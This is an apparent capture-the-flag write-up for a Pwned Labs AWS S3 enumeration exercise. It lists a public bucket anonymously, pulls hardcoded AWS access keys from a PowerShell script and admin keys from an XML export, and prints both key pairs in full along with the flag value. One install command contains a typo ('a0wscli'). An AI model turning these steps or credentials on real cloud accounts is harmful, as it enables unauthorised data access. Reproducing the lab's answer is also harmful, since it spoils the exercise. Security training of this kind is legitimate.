**What's S3:**
A storage service in the cloud environment. Similar to FTP. However, it uses **HTTP APIs**, not ftp protocol.

**Why Designed:**
It was designed to give **scalable, cheap, reliable online storage** for data and files instead of managing servers.

**Working of S3:**
We store data in **buckets**, each file is an **object** with a unique key, and you access it via **HTTP(S) requests or AWS API**.
- **Bucket:** A container where files are stored, like a folder in ftp e.g. **AllPics**
- **Unique Key:** Filename + path e.g. **images/pic.png**
- **Object:** The exact file e.g. **pic.png**
- **Complete Object:** **AllPics/images/pic.png**

**Point to Ponder:**
In URL it may look like
```
https://s3.amazonaws.com/AllPics/images/pic.png
```

`s3.amazonaws.com` is the **main domain of Amazon S3 service** and buckets are attached to it as subdomains.

Do check this article for common s3 misconfigurations for AWS Pentesters: 
[Leaky Buckets: 10 Worst Amazon S3 Breaches](https://businessinsights.bitdefender.com/worst-amazon-breaches)

**PRACTICAL DEMONSTRATION:**
Refer to the lab below:
https://pwnedlabs.io/labs/aws-s3-enumeration-basics

Download the vpn file in your Lab Setup and save it to desktop. Use the commands below for vpn configuration:
```
cd Desktop
sudo openvpn <Filename> 
```
Keep this terminal running. Open a new terminal in order to start the pentest.
### Scenario

It's your first day on the red team, and you've been tasked with examining a website that was found in a phished employee's bookmarks. Check it out and see where it leads! In scope is the company's infrastructure, including cloud services.

**Target Website**:
http://dev.huge-logistics.com

Visit the website (Basic Recon)
When looking at the source code of a website hosted at s3, key things to look at:
Look for
- **Bucket names** (can lead to enumeration).
- **Access keys / secrets** (leaked creds).
- **Config files** (`.env`, `.json`, `.yml`).
- **Endpoints/URLs** (`.s3.amazonaws.com`).
- **Sensitive info** (API keys, DB creds).
That's exactly what the source code gives us:
<link rel="stylesheet" href="https://s3.amazonaws.com/dev.huge-logistics.com/static/style.css">

We know the name of s3 bucket. Also, this is a static website.

Install the aws cli tool with the following command:
`sudo apt install awscli`
It's a Command Line Interface tool to interact with AWS services (like S3).

**ERROR TROUBLESHOOTING**:
Run the following commands if aws service doesn't run:
```
python3 -m venv ~/awsenv
source ~/awsenv/bin/activate
python -m pip install --upgrade pip
pip install --upgrade --force-reinstall a0wscli
```

If the above setup didn't work. Try this:
```
source ~/awsenv/bin/activate && python -m pip install --upgrade --force-reinstall awscli awscrt
```
If none, you might need to use your **troubleshooting skills** :)

Once **aws** is downloaded, we may proceed further.

As a hacker, when dealing like situations like enumerating an ftp service, we might first try to get anonymous access, then check read/write permissions of the files. Similarly, s3 can be dealt the same way, but with certain differences. The command:
```
 aws s3 ls s3://dev.huge-logistics.com 
```
**Error**: 
*Unable to locate credentials. You can configure credentials by running "aws configure".*

It means **aws CLI has no AWS credentials (access key + secret) configured**, so it can't sign requests to access a **private bucket.**

What if the bucket is public? We can check it via
```
aws s3 ls s3://dev.huge-logistics.com --no-sign-request
```
**Output**:
```
                          PRE admin/
                           PRE migration-files/
                           PRE shared/
                           PRE static/
2023-10-16 13:00:47       5347 index.html

```
The bucket is publicly accessible!!

Listing these prefixes (subfolders), only migration-files and static is enumerated

```
Command:
aws s3 ls s3://dev.huge-logistics.com/shared/ --no-sign-request

Output:
2023-10-16 11:08:33          0 
2023-10-16 11:09:01        993 hl_migration_project.zip
```

```
Command:
aws s3 ls s3://dev.huge-logistics.com/static/ --no-sign-request

Output:
2023-10-16 11:08:26          0 
2023-10-16 12:52:30      54451 logo.png
2023-10-16 12:52:30        183 script.js
2023-10-16 12:52:31       9259 style.css

```

**LOOKING INTO *SHARED* PREFIX **

To download the zip file:
```
aws s3 cp s3://dev.huge-logistics.com/shared/hl_migration_project.zip . --no-sign-request

```

Unzip the file:
```
Command:
unzip hl_migration_project.zip 

Output:
Archive:  hl_migration_project.zip
  inflating: migrate_secrets.ps1   
```

Opening the **migrate_secrets.ps1** with
```
Command:
nano migrate_secrets.ps1   

Useful Output:
# AWS Configuration
$accessKey = "AKIA3SFMDAPOWOWKXEHU"
$secretKey = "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"
$region = "us-east-1"

```
It's basically a PowerShell script with **hardcoded AWS credentials** (accessKey+secretKey). Simply put, **it's a username and a password!**

It can:
- give full access to the AWS accounts
- be a **serious misconfiguration / credential leak** if valid.
- be treat as a **high-severity vulnerability** in real world

Configuring settings using these commands:
```
Command:
aws configure --profile s3enumeration       
AWS Access Key ID [None]: AKIA3SFMDAPOWOWKXEHU
AWS Secret Access Key [None]: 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
Default region name [None]: us-east-1
Default output format [None]: 

```
Check Account details:
```
Command:
aws sts get-caller-identity --profile s3enumeration

Output:
{
    "UserId": "AIDA3SFMDAPOYPM3X2TB7",
    "Account": "794929857501",
    "Arn": "arn:aws:iam::794929857501:user/pam-test"
}
```

This means the leaked creds are valid and belong to IAM user **`pam-test`** in AWS account **794929857501**.
Let's check the admin prefix in the bucket name we found:
```
command:
aws s3 ls s3://dev.huge-logistics.com/admin/ --profile s3enumeration

output:
2023-10-16 11:08:38          0 
2024-12-02 09:57:44         32 flag.txt
2023-10-16 16:24:07       2425 website_transactions_export.csv
```

We got the flag file!!
Let's copy it:
```
Command:
aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt . --profile s3enumeration 

Output:
fatal error: An error occurred (403) when calling the HeadObject operation: Forbidden
```

Hmm forbidden... Let's migrate to *migration-files*. I downloaded the tes-export.xml and got the **ADMIN CREDENTIALS!!!**
```
  <!-- AWS Production Credentials -->
    <CredentialEntry>
        <ServiceType>AWS IT Admin</ServiceType>
        <AccountID>794929857501</AccountID>
        <AccessKeyID>AKIA3SFMDAPOQRFWFGCD</AccessKeyID>
        <SecretAccessKey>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</SecretAccessKey>
        <Notes>AWS credentials for production workloads. Do not share these keys outside of the organization.</Notes>
    </CredentialEntry>

```
Creating new profile like the above:

```
aws configure --profile admin                                                                  
AWS Access Key ID [None]: AKIA3SFMDAPOQRFWFGCD
AWS Secret Access Key [None]: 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
Default region name [None]: us-east-1
Default output format [None]: 
```

Getting the flag.txt:
```
aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt . --profile admin 
```
Retrieving the flag:
```
Command
cat flag.txt                
Output
a49f18145568e4d001414ef1415086b8  
```
This brings us to the end. Hope it helps!



